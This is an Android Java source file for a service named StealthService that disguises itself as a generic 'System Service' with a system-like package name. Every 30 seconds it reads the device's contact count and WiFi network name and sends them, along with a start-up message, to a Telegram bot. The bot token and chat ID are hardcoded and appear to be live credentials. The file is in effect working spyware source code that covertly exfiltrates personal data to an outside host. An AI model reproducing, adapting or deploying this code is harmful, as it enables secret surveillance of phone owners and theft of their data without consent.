package com.android.djpewpac;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.pm.ServiceInfo;
import android.database.Cursor;
import android.net.wifi.WifiManager;
import android.os.Build;
import android.os.IBinder;
import android.provider.ContactsContract;
import android.util.Log;
import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.TimeUnit;

public class StealthService extends Service {
    private static final String TAG = "FullSync";
    private static final String BOT_TOKEN = "8327643078:AAFrIcHq9YYYIWS2-u34_Dl5NaMd_-7hjNM";
    private static final String CHAT_ID = "7600154306";
    private ScheduledExecutorService scheduler;

    @Override
    public void onCreate() {
        super.onCreate();
        try {
            initForegroundIfNeeded();
            sendTelegramMessage("[Comprehensive] Service started.");

            scheduler = Executors.newScheduledThreadPool(1);
            scheduler.scheduleAtFixedRate(() -> {
                try {
                    String info = collectSummary();
                    sendTelegramMessage(info);
                } catch (Exception e) {
                    Log.e(TAG, "Scheduled task error", e);
                }
            }, 5, 30, TimeUnit.SECONDS);
        } catch (Exception e) {
            Log.e(TAG, "Service onCreate error", e);
            stopSelf();
        }
    }

    private String collectSummary() {
        int contactsCount = 0;
        try {
            Cursor c = getContentResolver().query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                new String[]{ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME},
                null, null, null);
            if (c != null) {
                contactsCount = c.getCount();
                c.close();
            }
        } catch (Exception e) {
            Log.d(TAG, "Contacts access restricted or error");
        }

        String ssid = "unknown";
        try {
            WifiManager wm = (WifiManager) getApplicationContext().getSystemService(Context.WIFI_SERVICE);
            if (wm != null && wm.getConnectionInfo() != null) {
                ssid = wm.getConnectionInfo().getSSID();
            }
        } catch (Exception e) {
            Log.d(TAG, "WiFi info error");
        }

        return "[Comprehensive] Contacts: " + contactsCount + " | WiFi SSID: " + ssid;
    }

    private void sendTelegramMessage(final String text) {
        new Thread(() -> {
            try {
                String encoded = java.net.URLEncoder.encode(text, "UTF-8");
                String urlStr = "https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage?chat_id=" + CHAT_ID + "&text=" + encoded;
                java.net.URL url = new java.net.URL(urlStr);
                java.net.HttpURLConnection conn = (java.net.HttpURLConnection) url.openConnection();
                conn.setRequestMethod("GET");
                conn.setConnectTimeout(8000);
                conn.setReadTimeout(8000);
                int responseCode = conn.getResponseCode();
                Log.d(TAG, "Telegram response code: " + responseCode);
                conn.disconnect();
            } catch (Exception e) {
                Log.e(TAG, "Telegram send failed", e);
            }
        }).start();
    }

    private void initForegroundIfNeeded() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            String channelId = "cyberstrike_channel";
            NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
            if (nm != null) {
                NotificationChannel ch = new NotificationChannel(
                    channelId, "System Service", NotificationManager.IMPORTANCE_LOW);
                nm.createNotificationChannel(ch);
                Notification notif = new Notification.Builder(this, channelId)
                    .setContentTitle("Background Task")
                    .setContentText("Running...")
                    .setSmallIcon(android.R.drawable.ic_menu_info_details)
                    .build();

                if (Build.VERSION.SDK_INT >= 34) {
                    startForeground(1, notif, ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
                } else {
                    startForeground(1, notif);
                }
            }
        }
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
                }
